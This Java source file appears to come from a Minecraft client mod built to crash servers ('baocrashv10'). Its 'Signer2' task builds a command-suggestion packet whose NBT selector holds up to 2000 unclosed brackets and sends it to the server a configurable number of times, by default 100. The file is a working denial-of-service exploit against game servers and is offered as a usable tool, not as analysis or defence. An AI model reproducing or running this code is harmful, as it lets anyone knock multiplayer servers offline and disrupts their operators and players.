package com.baosmp.baocrashv10.tasks;

import com.baosmp.baocrashv10.helpers.PacketHelper;
import com.baosmp.baocrashv10.helpers.PatternHelper;
import net.minecraft.network.packet.c2s.play.RequestCommandCompletionsC2SPacket;

public class TaskSigner2 implements NetTask {

    @Override public String name() { return "Signer2"; }
    @Override public String description() { return "Command suggestion selector burst"; }
    @Override public String[] argNames() { return new String[]{"packets", "chars"}; }

    @Override
    public void run(String[] args) {
        int packets = args.length > 0 ? Integer.parseInt(args[0]) : 100;
        int chars   = args.length > 1 ? Integer.parseInt(args[1]) : 500;
        String payload = "minecraft: tell @e[nbt={\"a\":"
            + "[" .repeat(Math.min(chars, 2000)) + "}]";
        for (int i = 0; i < packets; i++) {
            PacketHelper.send(new RequestCommandCompletionsC2SPacket(0, payload));
        }
    }
}